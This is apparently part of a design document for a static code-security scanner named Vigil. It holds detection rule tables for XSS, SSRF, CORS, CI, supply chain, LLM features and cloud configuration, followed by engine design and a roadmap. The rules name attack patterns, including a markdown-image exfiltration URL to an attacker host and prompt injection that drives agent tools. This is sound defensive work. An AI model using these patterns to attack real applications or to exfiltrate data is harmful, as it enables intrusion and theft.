| XSS-003 | Markdown rendered as HTML without sanitizing | `marked()`/`markdown-it({html:true})` output into a raw-HTML sink; `react-markdown` with `rehype-raw` and no `rehype-sanitize` | TS/JS | high | 4 | Sanitize after rendering; keep `rehype-raw` off |
| XSS-004 | `javascript:` URLs | `href={user.website}` / `src` from user data without scheme allowlist | TS/JS | med | 3 | Allow only `http(s):`/`mailto:` |
| XSS-005 | `postMessage` without origin check | `addEventListener('message', …)` handlers that never read `event.origin`; `postMessage(sensitive, '*')` | TS/JS | high | 4 | Check `event.origin` against an allowlist; explicit target origin |
| XSS-006 | Open redirect | `redirect()`, `res.redirect`, `router.push`, `window.location =` with `next`/`url`/`redirect`/`returnTo` from query without same-origin check | TS/JS, Py | high (pattern) | 3 (4 in auth flows, see AUTH-012) | Relative paths only, or allowlist |
| XSS-007 | Missing or weak CSP | No CSP in `next.config` headers, `middleware`, `vercel.json`, `_headers`, `netlify.toml`, `helmet()`; CSP with `unsafe-inline` + `unsafe-eval` in `script-src` | TS/JS, Py | high (detect), impact varies | 2 | Start with a report-only CSP, then enforce |
| XSS-008 | Clickjacking | No `X-Frame-Options` or `frame-ancestors` | all | high | 2 | `frame-ancestors 'none'` (or self) |
| XSS-009 | Unescaped JSON in `<script>` (SSR state injection) | `dangerouslySetInnerHTML={{__html: JSON.stringify(data)}}` inside `<script>` without escaping `<` | TS/JS | med | 4 | Escape `<`, `>`, `&`, U+2028/9, or `serialize-javascript` |

Not flagged: `target="_blank"` without `rel="noopener"` (modern browsers default to noopener).

### 3.8 SSRF and file handling (SSRF, FILE)

| ID | Attack | Heuristic | Stacks | Conf. | Urg. | Fix |
|---|---|---|---|---|---|---|
| SSRF-001 | Server-side request forgery (reach cloud metadata, internal services) | `fetch/axios/got/undici/requests/httpx` with a URL from the request (`url`, `imageUrl`, `link`, `webhookUrl`, `callback`, `feed`) in link previews, "import from URL", image proxies, webhook testers; no allowlist / private-IP block | TS/JS, Py | med | 4 (5 on AWS/GCP backends) | Allowlist hosts; resolve and block private/link-local ranges; no redirects; fixed egress proxy |
| SSRF-002 | Open image optimizer | Next.js `images.remotePatterns` with `hostname: '**'` or `domains: ['*']` | TS/JS | high | 3 | List exact hosts |
| SSRF-003 | Headless browser / PDF renderer on user URLs or HTML | `page.goto(userUrl)`, `page.setContent(userHtml)` in Puppeteer/Playwright; wkhtmltopdf on user HTML | TS/JS, Py | med | 4 | Allowlist; disable JS/file:// ; sandboxed worker |
| FILE-001 | Unrestricted upload | `multer` without `limits`/`fileFilter`; `formidable` without `maxFileSize`; trusting client `mimetype`; storing under `public/` with the original name; Supabase storage `upload(path)` with path from user input | TS/JS, Py | med | 4 | Size limits, magic-byte checks, random names, separate storage |
| FILE-002 | Stored XSS via uploads served from the app origin | Serving user uploads (SVG/HTML) from the same origin with user-controlled `Content-Type` | TS/JS, Py | med | 4 | Separate domain, `Content-Disposition: attachment`, `X-Content-Type-Options: nosniff` |
| FILE-003 | Zip slip / tar slip | `adm-zip extractAllTo`, `unzipper`, `tar.x`, Python `zipfile.extractall`, `tarfile.extractall` without `filter='data'` on user archives | TS/JS, Py | high (API) | 4 | Validate each entry path; Python 3.12 `filter='data'` |
| FILE-004 | Long-lived signed URLs for private files | `createSignedUrl(path, 60*60*24*365)`, S3 presign > 7 days | TS/JS, Py | high | 2 | Short expiry |

### 3.9 CORS and CSRF (CORS, CSRF)

| ID | Attack | Heuristic | Stacks | Conf. | Urg. | Fix |
|---|---|---|---|---|---|---|
| CORS-001 (MVP) | Any site can read authenticated responses | `Access-Control-Allow-Origin` reflecting the request `Origin` (`origin: true`, `cb(null, true)`, `setHeader('…Allow-Origin', req.headers.origin)`) **with** `Access-Control-Allow-Credentials: true` -> 5; `*` on routes that read cookies/session or return user data -> 3; boilerplate `corsHeaders = {'Access-Control-Allow-Origin': '*'}` in Supabase Edge Functions that use bearer auth -> 2 (FYI) | TS/JS, Py, Deno | high | 5 / 3 / 2 | Explicit origin allowlist; never reflect with credentials |
| CORS-002 | Broken origin allowlist | `origin.includes('example.com')`, `endsWith('example.com')` (matches `evil-example.com`), unescaped dots in regex | TS/JS, Py | high | 4 | Exact match against a list of full origins |
| CSRF-001 | Cross-site request forgery on cookie-session apps | Cookie-based sessions with state-changing `GET` routes, or `POST` without CSRF token and without `SameSite=Lax/Strict`; Django `@csrf_exempt`; Flask-WTF `WTF_CSRF_ENABLED = False` | TS/JS, Py | med | 3 | SameSite cookies + CSRF tokens; no state changes on GET |

### 3.10 Security headers and configuration (CFG)

| ID | Attack | Heuristic | Stacks | Conf. | Urg. | Fix |
|---|---|---|---|---|---|---|
| CFG-001 | Debug mode in production | Django `DEBUG = True` (not env-guarded), Flask `app.run(debug=True)`, FastAPI `debug=True`, Werkzeug debugger reachable | Py, TS/JS | high | 4 | Env-driven, off in prod |
| CFG-002 | Public source maps | `productionBrowserSourceMaps: true`, Vite `build.sourcemap: true` (not `'hidden'`) | TS/JS | high | 2 | Off or `hidden` + upload to error tracker |
| CFG-003 | Verbose errors to clients | Returning `err.stack`, `err.message`, `str(e)`, raw DB/Supabase error objects in responses | TS/JS, Py | med | 2 | Generic message, log details server-side |
| CFG-004 | Exposed admin/tooling panels | Django admin at default `/admin/`, Flask-Admin, AdminJS, Bull Board, Prisma Studio, phpMyAdmin in compose, without auth/IP restriction | all | med | 4 | Auth + IP allowlist; non-default path is not security but cuts noise |
| CFG-005 | Default credentials | Compose/env with `POSTGRES_PASSWORD=postgres`, `minioadmin`, `admin/admin`, Grafana `admin`, RabbitMQ `guest` | all | high | 4 (5 if the port is published) | Random credentials from secrets |
| CFG-006 | Services published on all interfaces | Compose `ports: "5432:5432"`, `"6379:6379"`, `"27017:27017"` (binds 0.0.0.0); Redis without `requirepass` | all | high | 4 | `127.0.0.1:5432:5432` or internal network only |
| CFG-007 | Debug endpoints that dump config | Routes returning `process.env`, `os.environ`, `settings`, headers | TS/JS, Py | high | 5 | Remove |
| CFG-008 | TLS verification disabled | `rejectUnauthorized: false`, `NODE_TLS_REJECT_UNAUTHORIZED=0`, `verify=False` | TS/JS, Py | high | 3 | Fix the CA chain instead |
| CFG-009 | Weak crypto / weak randomness | `crypto.createCipher` (no IV), ECB, DES/RC4, hardcoded IV/key, `Math.random`/`random` for ids, tokens, invite codes | TS/JS, Py | high | 3 (4 for tokens) | AES-GCM with random IV, `crypto.randomBytes`/`secrets` |
| CFG-010 | Middleware-only auth on a vulnerable Next.js version | Auth enforced only in `middleware.ts` and Next.js version in the range affected by CVE-2025-29927 (`x-middleware-subrequest` bypass) | TS/JS | high | 5 | Upgrade; also check auth in handlers |
| CFG-011 | Missing baseline headers | No HSTS, `X-Content-Type-Options`, `Referrer-Policy`, `Permissions-Policy` in any header config | all | high | 2 | Add a headers block |

### 3.11 Dependencies and supply chain (DEP)

| ID | Attack | Heuristic | Conf. | Urg. | Fix |
|---|---|---|---|---|---|
| DEP-001 (MVP) | Known-vulnerable package versions | Parse lockfiles (`package-lock.json`, `pnpm-lock.yaml`, `yarn.lock`, `bun.lock`, `requirements*.txt` with pins, `poetry.lock`, `uv.lock`, `Pipfile.lock`) and match against the **local OSV database**; enrich with KEV and EPSS that Vigil already fetches | high (version match; reachability not proven) | 5 if in KEV or EPSS >= threshold or critical in a direct dep; 4 high direct; 3 others/transitive | Upgrade to the fixed version shown |
| DEP-002 | Malicious packages | OSV `MAL-` advisories matched in the lockfile | high | 5 | Remove, rotate secrets present on machines that installed it |
| DEP-003 | Typosquats and "slopsquatting" (AI-hallucinated package names) | Names at edit distance 1-2 from a bundled list of top npm/PyPI packages and not in that list; scoped names imitating popular ones; optional `--online` registry existence/age check | med | 4 | Verify the package; pin the intended one |
| DEP-004 | No lockfile / floating versions | Missing or untracked lockfile; `*`, `latest`, `x` ranges; unpinned `requirements.txt` | high | 3 | Commit the lockfile; use `npm ci`/`--frozen-lockfile` |
| DEP-005 | Install-time scripts | Lockfile entries with `hasInstallScript: true` / `requiresBuild`; no `ignore-scripts` or pnpm `onlyBuiltDependencies` policy | high | 2 | Allowlist packages that may run scripts |
| DEP-006 | Dependency confusion / unusual sources | Dependencies from git URLs, tarball URLs, `http://` registries; pip `--extra-index-url`; `.npmrc` with unknown registries; internal-looking unscoped names | med | 3-4 | Scoped packages with a scoped registry; `--index-url` only |
| DEP-007 | End-of-life runtimes | `engines.node` < current LTS, `FROM node:16`, `python:3.8`, `runtime: nodejs16.x` | high | 3 | Upgrade runtime |

### 3.12 CI/CD (CI)

| ID | Attack | Heuristic | Conf. | Urg. | Fix |
|---|---|---|---|---|---|
| CI-001 | `pull_request_target` "pwn request" | Workflow on `pull_request_target` (or `workflow_run`) that checks out the PR head (`ref: ${{ github.event.pull_request.head.sha }}`/`head.ref`) and runs build/install/test | high | 5 | Use `pull_request`; never run untrusted code with secrets |
| CI-002 | Script injection in workflows | `${{ github.event.issue.title }}`, `…pull_request.title/body`, `head_ref`, `comment.body` inside `run:` | high | 4 | Pass through `env:` and quote |
| CI-003 | Secret exposure in CI | Literal secrets in workflows; `echo ${{ secrets.X }}`; `set -x` with secrets; uploading `.env` as artifact | high | 4-5 | GitHub secrets, masking, never echo |
| CI-004 | Unpinned third-party actions | `uses: owner/action@v3` or `@main` for non-GitHub-owned actions (cf. the 2025 tj-actions compromise) | high | 2 | Pin to a full commit SHA; Dependabot for actions |
| CI-005 | Over-broad token permissions | No top-level `permissions:` or `write-all` | high | 2 | `permissions: contents: read` and widen per job |
| CI-006 | Self-hosted runners on public repos | `runs-on: self-hosted` in a public repo | high | 4 | GitHub-hosted runners for public repos |
| CI-007 | Long-lived cloud credentials in CI | `AWS_ACCESS_KEY_ID` secrets instead of OIDC `id-token: write` | med | 2 | OIDC federation |

### 3.13 LLM and AI features (LLM)

| ID | Attack | Heuristic | Conf. | Urg. | Fix |
|---|---|---|---|---|---|
| LLM-001 (stretch MVP) | LLM provider key in the client: anyone can spend on your account | `dangerouslyAllowBrowser: true`; `anthropic-dangerous-direct-browser-access`; client files calling `api.openai.com`/`api.anthropic.com`/`openrouter.ai` with a key; public-prefixed LLM keys (SEC-002) | high | 5 | Proxy through a server route with auth and limits |
| LLM-002 | Denial of wallet: unauthenticated or unlimited AI endpoint | Route that calls an LLM SDK (`openai`, `@anthropic-ai/sdk`, `ai` (Vercel AI SDK), `langchain`) with no auth and no rate limit; `model`/`max_tokens` taken from the request | med | 4 | Auth, per-user quotas, fixed model and max tokens, spend alerts at provider |
| LLM-003 | Prompt injection that drives tools ("lethal trifecta") | Tool definitions (`tools:`, AI SDK `tool()`, function calling, MCP clients) with side effects (DB write, email send, HTTP fetch, file write, shell) in an agent that also ingests untrusted content (web pages, uploaded files, emails, tickets) and has no confirmation step | low-med | 4 | Human confirmation for side-effect tools; separate untrusted content; least-privilege tools; egress allowlist |
| LLM-004 | Unsafe use of model output | Model output into `eval`, `new Function`, `exec`, `child_process`, SQL strings, `dangerouslySetInnerHTML`, file paths | high (direct flow) | 5 | Treat output as untrusted input: parse, validate, sanitize |
| LLM-005 | Data exfiltration via rendered output | Chat UIs rendering model markdown images/links from any domain (auto-loaded `![](https://attacker/?q=secret)`); fetch tools without domain allowlist | med | 4 | Disable remote images or proxy+allowlist; egress allowlist |
| LLM-006 | Secrets or authorization in the system prompt | API keys, internal URLs or "only tell admins…" rules inside prompt strings | med | 4 | Secrets never in prompts; enforce authz in code before calling the model |
| LLM-007 | Client-controlled system role | Messages array accepted from the client including `role: 'system'`/`developer` entries | high | 4 | Build the system prompt server-side; accept only user content |
| LLM-008 | RAG cross-tenant leakage | Vector search (`match_documents` RPC, pgvector `<->`, Pinecone/Qdrant query) without user/org filter | low-med | 4 | Filter by tenant in the query and in RLS |

### 3.14 Infrastructure as code (IAC)

| ID | Attack | Heuristic | Conf. | Urg. | Fix |
|---|---|---|---|---|---|
| IAC-001 | Public cloud buckets | Terraform `acl = "public-read"`, `block_public_acls = false`, bucket policy `Principal: "*"`; GCS `allUsers` | high | 5 for writable, 4 readable | Private buckets, CloudFront/OAC or signed URLs |
| IAC-002 | Open security groups | `0.0.0.0/0` / `::/0` on 22, 3389, 5432, 3306, 6379, 27017, 9200 | high | 5 (DB ports), 4 (SSH/RDP) | Restrict sources; bastion/VPN/SSM |
| IAC-003 | Public databases | `publicly_accessible = true` (RDS), Cloud SQL `authorized_networks 0.0.0.0/0` | high | 5 | Private networking |
| IAC-004 | Wildcard IAM | `"Action": "*"` with `"Resource": "*"` | high | 4 | Least privilege |
| IAC-005 | Insecure containers | Dockerfile with no `USER` (runs as root), secrets in `ENV/ARG`, `COPY .env`, `ADD http…`, `:latest` base | high | 2-4 | Non-root user, multi-stage build, build secrets |
| IAC-006 | Kubernetes basics | `privileged: true`, `hostPath`, `runAsUser: 0`, no resource limits | high | 3 | Pod Security Standards "restricted" |

### 3.15 Business logic (BIZ)

Honest note: business-logic bugs are the hardest to find statically. These rules raise **questions**
("does this redeem endpoint lock the row?"), not verdicts; AI Explain can turn them into a short
checklist for the tech.

| ID | Attack | Heuristic | Conf. | Urg. | Fix |
|---|---|---|---|---|---|
| BIZ-001 | Race conditions on credits, coupons, balances, inventory (parallel requests spend once, use many times) | Read-then-write: select `credits`/`balance`/`stock`/`uses`, compare in code, then update with a computed value, without transaction/`FOR UPDATE`/atomic `credits = credits - 1 WHERE credits >= 1` / unique constraint | low-med | 4 | Atomic conditional update or row lock; unique constraints for single-use |
| BIZ-002 | Negative, zero or fractional quantities/amounts | `quantity`, `amount`, `credits`, `seats` from request with no `min(1)`/`int()`/`positive()` in the schema | med-low | 4 | Validate ranges and integer types |
| BIZ-003 | Free-trial / signup-bonus abuse | Credits granted at signup with no email verification or per-device/payment-method limit | low | 2 | Grant after verification; limits |
| BIZ-004 | Self-referral / referral loops | Referral reward without checking referrer != referee and payment completion | low | 2 | Reward after first paid invoice; block self |
| BIZ-005 | Client-computed totals, tax or discount | Totals/tax/discount fields from the client used server-side (generalises PAY-006) | med | 4 | Recompute server-side |

### 3.16 Mobile basics (MOB), only where cheap

| ID | Attack | Heuristic | Conf. | Urg. | Fix |
|---|---|---|---|---|---|
| MOB-001 | Secrets in the app bundle | `EXPO_PUBLIC_*` secrets, `app.json`/`app.config` `extra` with secret-like keys, keys in `Info.plist`/`strings.xml` | high | 5 | Server proxy |
| MOB-002 | Insecure Android/iOS config | `android:debuggable="true"`, `usesCleartextTraffic="true"`, exported components without permission; iOS `NSAllowsArbitraryLoads` | high | 3 | Fix flags |
| MOB-003 | Tokens in plain storage | Auth tokens in `AsyncStorage` instead of `expo-secure-store`/Keychain | med | 2 | Secure storage |

### 3.17 Honest detectability summary

| Category | Static detectability | Expected false-positive rate at default confidence | Notes |
|---|---|---|---|
| Secrets (provider patterns), `.env` tracked | Very high | < 5% | Generic entropy rule is noisy, so it is off by default |
| Supabase/Firebase config (RLS, policies, rules, grants, buckets) | High **if migrations/rules are in the repo** | 5-10% | Many vibe-coded apps changed the DB in the dashboard: no migrations = we say "cannot see your database rules" and recommend `supabase db pull` |
| Framework misuse (webhook without verify, JWT decode, dangerouslySetInnerHTML, CORS reflect+creds, `shell=True`) | High | 10-20% | FPs mostly from verification done in a helper we did not resolve: import resolution fixes most |
| CI/CD, IaC, Docker, headers config | High | 5-15% | Headers may be set at CDN level, outside the repo: urgency kept low |
| Dependencies (OSV) | High for "version is affected" | Low for the match, high for "actually exploitable" | We do not prove reachability; KEV/EPSS enrich priority |
| Missing auth on routes, IDOR, mass assignment, server actions | Medium | 20-40% | Depends on middleware, RLS, custom auth helpers; config lets users declare their helpers |
| Injection with taint across functions/files, SSRF | Medium-low without a taint engine | 20-40% | MVP flags only same-function flows; v2 adds intra-file taint via tree-sitter |
| Business logic, prompt injection, race conditions | Low | High | Reported as questions, capped at urgency 3-4; PROTECT and AI review do more here than static rules |

---

## 4. Engine design

### 4.1 Fit with the existing model

- **Finding**: reuse `vigil.models.Finding` unchanged in the MVP.
  - `source = "code-check"` (static) and `"protect"` (runtime events).
  - `key = f"{rule_id}:{relpath}:{anchor}"`, where `anchor` is a short hash of the normalised matched
    text plus the enclosing symbol name (function/route), **not the line number**, so moving code does
    not create a "new" finding. Fingerprint stays `sha256(source|key)[:24]`.
  - `asset = ` repo identity: `code_check.name` from config, else git remote `owner/repo` (credentials
    stripped), else the directory name.
  - `title` = rule title + `path:line`; `detail` = why it matters, the fix text, and two machine-readable
    tags parsed by urgency: `Confidence: high|medium|low.` and `Rule urgency: N.` (same pattern as
    kev-exposure's "Version check:" sentence); `url` = rule docs page.
  - Later (v2), a nullable `meta` JSON column via the existing `_FINDING_MIGRATIONS` mechanism (rule id,
    path, line, confidence, CWE) instead of parsing text.
- **Severity mapping**: rule urgency 5 -> CRITICAL, 4 -> HIGH, 3 -> MEDIUM, 2 -> LOW.
- **Urgency**: add a `code-check` branch to `urgency.level()`: take the rule's default urgency, cap by
  confidence (low <= 3, medium <= 4, high uncapped), and raise SEC-001/003 to 5 only for live-key
  patterns. Add a `protect` branch: `canary.token_used` and `honey.route_hit` -> 5;
  `webhook.signature_failed` burst (>= 3 in 10 min) -> 5, single -> 4; auth anomalies -> 4; others by severity.
- **Triage**: unchanged. `vigil findings resolve/ignore` and the Telegram buttons work on code-check
  findings. Additionally, a rule that **stops matching** on a later run auto-marks the finding
  `resolved` with note "no longer found by code-check" (audit-logged), because unlike external signals
  a code finding has a clear "fixed" state.
- **Telegram**: one message per run (not per finding) with counts per urgency level and the top cards;
  `tech_steps()` gets a `code-check` branch: file:line, rule, deterministic fix steps, docs link.
  Never includes secret values.
- **Audit log**: each `code-check` run, each `fix --apply`, and each AI call (provider, rule id,
  byte count sent, no content) are audit events.

### 4.2 Rule format

Two kinds, same metadata:

1. **YAML pattern rules** (most rules), in `src/vigil/codecheck/rules/*.yaml`:
   `id, title, category, stacks (when), files (globs), confidence, urgency, cwe, owasp, message, fix,
   docs, patterns` where patterns support: `regex`, `all` / `any` / `not` combinators, `inside-file`
   and `not-inside-file` (e.g. "file mentions `checkout.session.completed` but not `constructEvent`"),
   `in-client-file` / `in-server-file` predicates from the stack detector, and per-rule tests embedded
   as `examples: {bad: [...], good: [...]}` that the test suite runs.
2. **Python checks** for structured inputs where regex is the wrong tool: SQL migrations (statement
   splitter + small parser for `create table`, `enable row level security`, `create policy`, `security
   definer`, `grant`), Firebase rules, GitHub workflow YAML, lockfiles + OSV, compose files, Next.js
   route/middleware/server-action mapping, client/server file classification.

Both produce the same internal `Match(rule_id, path, line, col, snippet_redacted, symbol)` turned into
`Finding`.

### 4.3 Build vs integrate: recommendation

| Option | Licence | Compatible with Vigil (AGPL-3.0)? | Verdict |
|---|---|---|---|
| Own Python engine (regex + structured parsers), zero new deps | ours (AGPL) | yes | **MVP core.** Fits the stack-specific checks (Supabase, webhooks, Next.js) that generic tools do not cover well, keeps `pip install` light |
| tree-sitter (`py-tree-sitter` + JS/TS/Python grammars) | MIT | yes | **v2, optional extra** (`vigil-security[code]`) for function scoping and intra-file taint |
| Semgrep CE engine | LGPL-2.1 | yes as a subprocess | Optional external binary only |
| **Semgrep Registry rules** | Semgrep Rules License v1.0 (not OSI; restricts use in products/services offered to others) | **No: do not vendor or ship** | Users may run their own Semgrep separately |
| Opengrep (Semgrep CE fork) + opengrep-rules | LGPL-2.1 (engine); rules forked from pre-2025 community rules, verify per file | yes as subprocess; rules only after a per-file licence check | Optional runner in v3 (`--engine opengrep` if binary on PATH), like subfinder/nuclei today via `tooling.py` |
| gitleaks | MIT | yes | Adapt patterns with attribution in MVP; optional binary for `--history` scans |
| TruffleHog | AGPL-3.0 | yes | Heavy; optional subprocess for verified-secret checks (network, opt-in) |
| detect-secrets (Yelp) | Apache-2.0 | yes (Apache-2.0 -> GPLv3/AGPLv3 one-way compatible) | Idea source for entropy plugins |
| OSV data (osv.dev) | Mostly CC-BY-4.0 (per-source licences vary) | yes with attribution | **MVP**: local DB per ecosystem, attribution in report footer |
| OSV-Scanner | Apache-2.0 | yes | Optional subprocess alternative; MVP uses our own lockfile parsers + OSV DB |
| Bandit | Apache-2.0 | yes | Rule ideas for Python; not a dependency |
| zizmor (GitHub Actions auditor) | MIT | yes | Optional subprocess in v2 for CI rules beyond our basics |
| Checkov / hadolint | Apache-2.0 / GPL-3.0 | yes (subprocess) | Optional in v3 for IaC depth |
| pglast (Postgres parser) | GPL-3.0+ | yes (GPLv3 and AGPLv3 combinable) | Candidate for v2 SQL precision; native build, so optional |
| sqlglot | MIT | yes | Alternative SQL parser, pure Python; consider in v2 |

**Recommendation**: build our own small engine for the MVP (pure Python, stdlib + existing `pyyaml`),
because the highest-value checks are stack-specific and absent from generic rule sets, and because a
zero-dependency install matches Vigil's "small, auditable" promise. Treat other tools as **optional
external binaries** discovered on PATH, exactly like subfinder/nuclei today, so licences never mix in
our distribution and Vigil never fails if they are missing. Never ship Semgrep Registry rules.

### 4.4 Offline-first and performance targets

- No network in `vigil code-check` unless a flag asks for it (`update-db`, `--online` typo checks,
  AI steps, notify). The command prints "offline" in the report header.
- OSV DB: `vigil code-check update-db --ecosystems npm,PyPI` downloads public OSV exports and builds a
  compact SQLite index (package -> affected ranges, fixed versions, aliases, severity). Stored in the
  state dir; age shown in the report; warning if older than 7 days. Only package names in our index are
  queried locally, so private package names never leave the machine.
- Targets (Apple M1 / 4-core Linux, cold cache):
  - pre-commit `--staged` on <= 20 files: < 1 s.
  - typical vibe-coded repo (~2k files, ~80k LOC): < 5 s.
  - 10k files / 400k LOC: < 30 s, < 400 MB RAM.
  - SQL/rules/workflow parsing: linear in file size; no file > 1 MB scanned (logged as skipped).
- Single process; optional `--jobs N` with a process pool in v2.

### 4.5 Noise control

- **Stack gating**: rules declare stacks; a Firebase rule never runs on a Supabase app.
- **Confidence threshold**: `--min-confidence` default `medium`; low-confidence rules are opt-in.
- **Urgency caps by confidence** (section 4.1).
- **Baseline**: `vigil code-check --update-baseline` writes `.vigil/code-check-baseline.json`
  (fingerprints only, no snippets, safe to commit). With a baseline, only new findings fail CI or alert.
- **Only-new modes**: `--new-only` (vs baseline) and `--changed <git-ref>` (only files changed since a ref);
  `--staged` for pre-commit.
- **Inline ignore**: `// vigil-ignore PAY-001: verified in lib/stripe.ts` or `# vigil-ignore …`; a reason
  is required (reasonless ignores are themselves reported at urgency 2).
- **Path ignore**: `.vigilignore` (gitignore syntax) and `code_check.exclude` in `vigil.yaml`.
- **Per-rule config**: enable/disable, override urgency, declare project auth helpers
  (`auth_helpers: [requireUser, withAuth]`) and webhook verifiers, which removes most AUTH-001/PAY-001 FPs.
- **Grouping**: one finding per rule per file with an occurrence count, not one per line.
- **Feedback loop**: "Not relevant" in Telegram on a code-check finding adds it to the baseline
  (audit-logged).

### 4.6 Outputs

- Markdown report (existing `report.py` style, grouped by urgency, then category).
- Terminal summary with exit codes: `0` nothing at/above `--fail-on`, `1` findings at/above it, `2` error.
  Default `--fail-on` none locally, `5` in the GitHub Action template.
- JSON (`--format json`) for scripting.
- **SARIF 2.1.0** (`--format sarif`) for GitHub code scanning: rule metadata (`shortDescription`,
  `help` with fix text, `properties.tags` with CWE/OWASP, `security-severity` derived from urgency),
  `partialFingerprints` from our anchor so GitHub tracks moves.
- Telegram/email via the existing notify path when run with `--notify` or from `vigil watch`.
- GitHub Action (composite, in this repo under `action/code-check/`): installs `vigil-security`, runs
  `vigil code-check --format sarif`, uploads with `github/codeql-action/upload-sarif` **pinned by SHA**,
  optional `fail-on`. Pre-commit: `.pre-commit-hooks.yaml` entry `vigil-code-check` (`--staged`).

### 4.7 CLI surface (proposed)

```
vigil code-check [PATH] [--format md|json|sarif] [--output FILE]
                 [--min-confidence high|medium|low] [--fail-on 5|4|3|2]
                 [--baseline FILE] [--update-baseline] [--new-only]
                 [--staged | --changed REF] [--rules ID,...] [--history] [--notify]
vigil code-check rules [--stack nextjs|supabase|...]        # list rules with confidence/urgency
vigil code-check update-db [--ecosystems npm,PyPI]          # explicit network: OSV download
vigil code-check explain <fingerprint>                      # AI, opt-in (v2)
vigil code-check fix <fingerprint> [--apply]                # AI diff, opt-in (v2)
vigil code-check probe --target http://localhost:3000       # v2, own app only
vigil protect init <app> | snippet <kind> --lang ts|py      # v2
```

Config block in `vigil.yaml`:

```yaml
code_check:
  paths: ["~/code/my-saas"]        # re-checked by `vigil watch`
  name: my-saas                    # asset label
  min_confidence: medium
  exclude: ["scripts/legacy/**"]
  auth_helpers: [requireUser]
  webhook_verifiers: [verifyStripe]
  test_command: "npm test"         # used to validate AI fixes (v2)
  ai: { enabled: false, provider: anthropic, api_key: ${ANTHROPIC_API_KEY}, language: it }
```

---

## 5. Phased roadmap

### MVP (target: v0.3), 15 high-confidence checks

| # | Rule | Why it is in |
|---|---|---|
| 1 | PAY-001 webhook without signature verification (Stripe, Lemon Squeezy, PayPal, Paddle, Svix) | The reel; direct money loss |
| 2 | PAY-006 client-trusted price/amount | Direct money loss, common in AI code |
| 3 | PAY-007 success-URL unlock | Same family as the reel |
| 4 | SEC-001 hardcoded provider secrets (redacted output) | Most common, highest confidence |
| 5 | SEC-002 secrets behind public env prefixes (incl. LLM keys, `dangerouslyAllowBrowser`) | Very common in Vite/Next apps |
| 6 | SEC-003 `.env` and key files tracked by git | Trivial, high impact |
| 7 | SUPA-001 table without RLS | Top Supabase failure |
| 8 | SUPA-002 `USING (true)` / `WITH CHECK (true)` and "any authenticated user" policies | Top Supabase failure |
| 9 | SUPA-003 `service_role` key in client code or public env | Full DB bypass |
| 10 | AUTH-001 missing auth on API routes and server actions that write or use admin clients | Most common authz hole |
| 11 | AUTH-002 client-side-only admin checks (+ AUTH-003 `user_metadata` roles) | Typical vibe-coded pattern |
| 12 | AUTH-005 JWT decode-without-verify / `none` / verify disabled (+ AUTH-006 literal secrets) | High confidence |
| 13 | XSS-001 `dangerouslySetInnerHTML` / `v-html` / `{@html}` without sanitizer | High confidence pattern |
| 14 | CORS-001 reflected origin with credentials, `*` on authenticated routes | High confidence |
| 15 | DEP-001 vulnerable dependency versions (OSV offline DB, KEV/EPSS enrichment) | Reuses Vigil's KEV/EPSS strength |

Stretch, if time allows: FIRE-001, LLM-001 (partly covered by SEC-002), CI-001.

MVP also includes: stack detector, file walker, YAML + Python rule loader, Finding mapping and
anchors, redaction, urgency branch, Markdown/JSON/SARIF output, baseline + inline ignore + `.vigilignore`,
`--staged`/`--changed`, Telegram run summary + `tech_steps` for code-check, `vigil watch` integration,
pre-commit hook definition, GitHub Action template, docs page per rule.

Not in MVP: AI Explain/Fix, PROTECT snippets and `/ingest`, probe mode, tree-sitter, git history scan.

**Acceptance criteria (MVP)**

1. For each of the 15 rules: a `vulnerable` fixture triggers it with the documented urgency and a
   `fixed` fixture produces zero findings for that rule (and no new findings from other rules).
2. Composite fixture apps:
   - `vibe-shop-vulnerable/`: Next.js (app router) + Supabase migrations + Stripe checkout and webhook,
     containing at least one instance of every MVP rule; `vibe-shop-fixed/` is the same app corrected.
   - `py-saas-vulnerable/` / `py-saas-fixed/`: FastAPI + Stripe + raw SQL + JWT.
   - `vite-firebase-vulnerable/` / `-fixed/` (if FIRE-001 lands).
   Expected findings are asserted from a golden JSON per fixture (rule id, path, urgency).
3. **Fixtures never contain real-looking secrets as literals in the repo** (GitHub push protection and
   other scanners would flag them, and so would Vigil itself). Secret-bearing fixture files are
   generated into a temp dir at test time from split strings, or use a documented test-only token
   format that the rule matches only under a test flag.
4. Precision check: run against 5-10 public starter templates (Next.js + Supabase, Vite + Supabase,
   Stripe samples), checked out locally by the maintainer; at default confidence, no more than 1 false
   positive per rule per repo, recorded in `docs/design/code-check-precision.md` (manual, not CI).
5. No secret value appears in any output (Markdown, JSON, SARIF, Telegram text, audit log): a test
   greps all outputs for the generated secrets.
6. `vigil code-check` makes **zero network calls** without `update-db`/`--notify`/`--online` (test with
   network disabled / respx asserting no calls).
7. Fingerprint stability: inserting lines above a match does not change its fingerprint; changing
   the vulnerable line's content does.
8. Baseline: after `--update-baseline`, a second run with `--new-only` returns 0 findings; adding a new
   vulnerable file returns exactly its findings.
9. SARIF validates against the 2.1.0 schema (vendored schema file in tests) and uploads in a test repo.
10. Performance: full fixture suite < 2 s; `--staged` on 20 files < 1 s.
11. Existing tests keep passing; `vigil watch` without `code_check` config behaves exactly as before.

### v2

- tree-sitter extra: function scoping, intra-file taint for INJ-001/003/008, SSRF-001, AUTHZ-001/003,
  LLM-004; import resolution for verifier/auth helpers (cuts PAY-001/AUTH-001 false positives).
- More rules: rest of PAY, AUTH-003/004/008/011/012, SUPA-004..009, FIRE-*, CI-*, LLM-*, CFG-*, FILE-*,
  DEP-002..005, SEC-004 (history), SEC-008 (import graph).
- **PROTECT**: `vigil protect init/snippet`, sensor `/ingest/v1` with HMAC, `protect` source + urgency
  rules, snippets (TS + Python) under MIT: webhook-failure reporter, auth anomaly reporter, authz-denied
  burst, honey routes, code canaries.
- **AI**: `explain` and `fix` with validation loop; Telegram buttons "Spiegami" / "Bozza di fix" on
  code-check findings when AI is enabled; local-model option.
- **Probe (own app only)**: `vigil code-check probe --target` limited to localhost/private IPs or
  ScopeGuard-verified hosts; non-mutating checks: response headers/CSP, CORS reflection with a fake
  origin, public source maps, exposed `/.env`/`/.git/config`, and a **webhook self-test** that sends a
  body with an invalid signature and an unknown event type (`vigil.selftest`) to the user's webhook
  route and reports if it answers 2xx (a correct handler rejects it before parsing). Requires
  `--i-own-this`, logged to the audit log, never runs in CI against production by default.

### v3

- Cross-file analysis (middleware matcher coverage, route maps, client/server import graph).
- Business-logic heuristics with AI-generated review questions per endpoint (BIZ-*).
- Mobile rules (MOB-*), IaC depth (optional Checkov/hadolint subprocesses), optional Opengrep runner.
- Pro: monitoring dashboard across repos/apps, managed `/ingest` collector, PR comments bot, monthly PDF.
